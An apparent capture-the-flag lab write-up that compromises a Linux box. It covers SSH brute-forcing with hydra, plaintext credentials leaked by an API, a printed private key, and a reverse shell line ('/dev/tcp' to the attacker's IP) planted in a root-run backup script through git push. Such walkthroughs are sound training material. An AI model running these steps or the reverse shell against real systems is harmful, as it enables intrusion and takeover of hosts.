## Initial Foothold

Port scan `192.168.111.125`
```
PORT      STATE SERVICE    VERSION
8080/tcp  open  http-proxy
|_http-title: My Haikus
|_http-open-proxy: Proxy might be redirecting requests
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 
|     Content-Type: text/html;charset=UTF-8
|     Content-Language: en-US
|     Content-Length: 3755
|     Date: Sun, 13 Dec 2026 06:20:37 GMT
|     Connection: close
|     <!DOCTYPE HTML>
|     <!--
|     Minimaxing by HTML5 UP
|     html5up.net | @ajlkn
|     Free for personal and commercial use under the CCA 3.0 license (html5up.net/license)
|     <html>
|     <head>
|     <title>My Haikus</title>
|     <meta charset="utf-8" />
|     <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
|     <link rel="stylesheet" href="/css/main.css" />
|     </head>
|     <body>
|     <div id="page-wrapper">
|     <!-- Header -->
|     <div id="header-wrapper">
|     <div class="container">
|     <div class="row">
|     <div class="col-12">
|     <header id="header">
|     <h1><a href="/" id="logo">My Haikus</a></h1>
|     </header>
|     </div>
|     </div>
|     </div>
|     </div>
|     <div id="main">
|_    <div clas
12445/tcp open  unknown
18030/tcp open  unknown
43022/tcp open  ssh        OpenSSH 8.4 (protocol 2.0)
```
Ports
- 8080 (web) - we see a bunch of usernames so I tried to cewl the website and hydra against ssh port. Nothing on feroxbuster.
```
┌──(kali㉿kali)-[~/offsec/hunit]
└─$ nano users.txt                                 

┌──(kali㉿kali)-[~/offsec/hunit]
└─$ cewl http://192.168.111.125:8080 -d 4 -m 5 --with-numbers -w  cewl1.txt
CeWL 6.2.1 (More Fixes) Robin Wood (robin@digi.ninja) (https://digi.ninja/)

┌──(kali㉿kali)-[~/offsec/hunit]
└─$ ls
cewl1.txt  users.txt

┌──(kali㉿kali)-[~/offsec/hunit]
└─$ hydra -L users.txt -P cewl1.txt ssh://192.168.111.125:43022 -V -f -u
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-13 01:30:21
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 296 login tries (l:4/p:74), ~19 tries per task
[DATA] attacking ssh://192.168.111.125:43022/
[ATTEMPT] target 192.168.111.125 - login "james" - pass "HTML5" - 1 of 296 [child 0] (0/0)
[ATTEMPT] target 192.168.111.125 - login "julie" - pass "HTML5" - 2 of 296 [child 1] (0/0)
[ATTEMPT] target 192.168.111.125 - login "jennifer" - pass "HTML5" - 3 of 296 [child 2] (0/0)
[ATTEMPT] target 192.168.111.125 - login "richard" - pass "HTML5" - 4 of 296 [child 3] (0/0)
[ATTEMPT] target 192.168.111.125 - login "james" - pass "html5up" - 5 of 296 [child 4] (0/0)
[ATTEMPT] target 192.168.111.125 - login "julie" - pass "html5up" - 6 of 296 [child 5] (0/0)
[ATTEMPT] target 192.168.111.125 - login "jennifer" - pass "html5up" - 7 of 296 [child 6] (0/0)
...
...
┌──(kali㉿kali)-[~/offsec/hunit]
└─$ hydra -L users.txt -e nsr ssh://192.168.111.125:43022 -V -f -u 
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).
...
...
┌──(kali㉿kali)-[~/offsec/hunit]
└─$ tr '[:upper:]' '[:lower:]' < cewl1.txt > cewl_lower.txt
┌──(kali㉿kali)-[~/offsec/hunit]
└─$ hydra -L users.txt -P cewl_lower.txt ssh://192.168.111.125:43022 -V -f -u 
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).
```

We go back to the webpage and click around. Under each links eg. `http://192.168.111.125:8080/article/the-taste-of-rain`, we find a comment about an api directory under view page source.
```
<!--
<a href="http://localhost:8080/api/">List all</a>
-->
```

It seems that with a slash, the webpage returns different output.
```
http://192.168.111.125:8080/api
Whitelabel Error Page
http://192.168.111.125:8080/api/
0	
string	"/api/"
id	13
1	
string	"/article/"
id	14
2	
string	"/article/?"
id	15
3	
string	"/user/"
id	16
4	
string	"/user/?"
id	17
```

```
http://192.168.111.125:8080/api/user/
0	
login	"rjackson"
password	"yYJcgYqszv4aGQ"
firstname	"Richard"
lastname	"Jackson"
description	"Editor"
id	1
1	
login	"jsanchez"
password	"d52cQ1BzyNQycg"
firstname	"Jennifer"
lastname	"Sanchez"
description	"Editor"
id	3
2	
login	"dademola"
password	"ExplainSlowQuest110"
firstname	"Derik"
lastname	"Ademola"
description	"Admin"
id	6
3	
login	"jwinters"
password	"KTuGcSW6Zxwd0Q"
firstname	"Julie"
lastname	"Winters"
description	"Editor"
id	7
4	
login	"jvargas"
password	"OuQ96hcgiM5o9w"
firstname	"James"
lastname	"Vargas"
description	"Editor"
id	10
```

Spray creds with hydra. We got a login with `dademola:ExplainSlowQuest110`
```
┌──(kali㉿kali)-[~/offsec/hunit]
└─$ hydra -C creds.txt ssh://192.168.111.125:43022 -V -f -u
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-13 02:03:34
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[WARNING] Restorefile (you have 10 seconds to abort... (use option -I to skip waiting)) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 5 tasks per 1 server, overall 5 tasks, 5 login tries, ~1 try per task
[DATA] attacking ssh://192.168.111.125:43022/
[ATTEMPT] target 192.168.111.125 - login "rjackson" - pass "yYJcgYqszv4aGQ" - 1 of 5 [child 0] (0/0)
[ATTEMPT] target 192.168.111.125 - login "jsanchez" - pass "d52cQ1BzyNQycg" - 2 of 5 [child 1] (0/0)
[ATTEMPT] target 192.168.111.125 - login "dademola" - pass "ExplainSlowQuest110" - 3 of 5 [child 2] (0/0)
[ATTEMPT] target 192.168.111.125 - login "jwinters" - pass "KTuGcSW6Zxwd0Q" - 4 of 5 [child 3] (0/0)
[ATTEMPT] target 192.168.111.125 - login "jvargas" - pass "OuQ96hcgiM5o9w" - 5 of 5 [child 4] (0/0)
[43022][ssh] host: 192.168.111.125   login: dademola   password: ExplainSlowQuest110
[STATUS] attack finished for 192.168.111.125 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-13 02:03:44
```



## Privesc
- `sudo -l` - nothing
- Check SUID - nothing
- Check capabilities - nothing

Run linpeas.sh. We found id_rsa for git user.
```
wget http://192.168.45.161:8080/linpeas.sh

╔══════════╣ Analyzing SSH Files (limit 70)                                                                                                               
                                                                                                                                                          
-rwxr-xr-x 1 root root 2590 Nov  5  2020 /home/git/.ssh/id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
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
qMb6iia+pJ6DLLAAAACnJvb3RAaHVuaXQ=
-----END OPENSSH PRIVATE KEY-----
-rwxr-xr-x 1 root root 564 Nov  5  2020 /home/git/.ssh/id_rsa.pub
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC2+L7/MgU/MJ+fYIEXEa1+WA9/qMvFj1kUTBk0dtCODfandxZvNAbBFY1JWUFjOPqxc+NxZNFzunTxYdv3/zkvT9/3iV9dQgH2m2Kkv0QfFJQPEaug/rQf2MlOPQq563LUb7FLK2L75COLqHGa5GtDh7lDqUGfzj8JcCdEfoYtgVHLAkRdC0scLC2WFUSo/sdkBYu0MWdZBXt4wX1EI0FVJYFt5AhNtkNJty2Dk/QffmKg+7rs/KCj1J9JFekE9UEjXd94EgjZXeIv4FDLqx4KPu0eP2k1hkVaOugpUIFmSgt8uxMdGRcMotEgK9wfDXI5ZR/iwU2deRyUcLGwRTp0kP2TuHCcrUSz5CCVdBJLQk6Y/BN+lGStfV3bsrfWuhA/9gZVtkkSLey0CZpneJDVxAzLY1DoRKi6k11B5UXLQThymn80PJrOH++3aKtzp9Q36N0W8JZlsg7qmaX4dY5TdTcDEVNJeZuuMwdqECvEyr8m1TAlq7LDT0Uq3JwQ7fM= root@hunit
```

We have backups.sh running every 3 minutes and pull.sh running every 2 minutes.
```
╔══════════╣ Check for vulnerable cron jobs (T1053.003)
╚ https://book.hacktricks.wiki/en/linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.html#enumerate-schedules                         
══╣ Cron jobs list (T1053.003)                                                                                                                            
/usr/bin/crontab                                                                                                                                          
incrontab Not Found
-rw-r--r-- 1 root root   74 Oct 31  2019 /etc/cron.deny                                                                                                   
-rw-r--r-- 1 root root   66 Jan 15  2021 /etc/crontab.bak

/etc/cron.d:
total 12
drwxr-xr-x  2 root root 4096 Nov  5  2020 .
drwxr-xr-x 51 root root 4096 Jan 15  2021 ..
-rw-r--r--  1 root root  128 Oct 31  2019 0hourly

/etc/cron.daily:
...
...

/var/spool/anacron:
total 16
drwxr-xr-x 2 root root 4096 Nov  6  2020 .
drwxr-xr-x 6 root root 4096 Nov  6  2020 ..
-rw------- 1 root root    9 Nov  6  2020 cron.daily
-rw------- 1 root root    0 Nov  6  2020 cron.monthly
-rw------- 1 root root    9 Nov  6  2020 cron.weekly
*/3 * * * * /root/git-server/backups.sh
*/2 * * * * /root/pull.sh
```

Login to git but there is limited commands we can do.
```
└─$ ssh -i id_rsa git@192.168.111.125 -p 43022
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
git> ls
unrecognized command 'ls'
git> whoami
unrecognized command 'whoami'
git> 
```

Instead we git clone the repository and hopefully be able to replace the backups.sh or pull.sh file.
```
┌──(kali㉿kali)-[~/offsec/hunit]
└─$ GIT_SSH_COMMAND='ssh -i id_rsa -p 43022' git clone git@192.168.111.125:/git-server

nano backups.sh
## add this line in
/bin/sh -i >& /dev/tcp/192.168.45.161/8080 0>&1
```

We need to set up an arbitrary config user email and name to push our changes.
```
┌──(kali㉿kali)-[~/offsec/hunit/git-server]
└─$ git config user.email "x@x.com"
git config user.name "x"

┌──(kali㉿kali)-[~/offsec/hunit/git-server]
└─$ git add .

┌──(kali㉿kali)-[~/offsec/hunit/git-server]
└─$ git commit -m "x"
[master cbb1277] x
 1 file changed, 2 insertions(+)
 mode change 100644 => 100755 backups.sh
   
┌──(kali㉿kali)-[~/offsec/hunit/git-server]
└─$ GIT_SSH_COMMAND='ssh -i ../id_rsa -p 43022' git push origin master
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enumerating objects: 5, done.
Counting objects: 100% (5/5), done.
Delta compression using up to 4 threads
Compressing objects: 100% (3/3), done.
Writing objects: 100% (3/3), 363 bytes | 363.00 KiB/s, done.
Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
To 192.168.111.125:/git-server
   b50f4e5..cbb1277  master -> master
```

Wait 3 minutes and obtain root shell at port 8080.

## Notes
**Can we change `pull.sh` too?**

No — and the distinction is important. Look at what's in the repo you cloned: `backups.sh`, `NEW_CHANGE`, `README`. **`pull.sh` is not in there.** It lives at `/root/pull.sh` as a standalone, root-owned script. It's the thing that _does_ the pulling — it isn't itself pulled from any repo. So:

- You can't reach it via `git push` (it's not a tracked file in the repo).
- You can't edit it directly (`/root`, mode 700, root-only).

`backups.sh` is special precisely because it's the one file that is **both** tracked in the repo you can push to **and** executed by root cron. That overlap is the whole vulnerability. `pull.sh` only has the second property, not the first, so it's out of reach.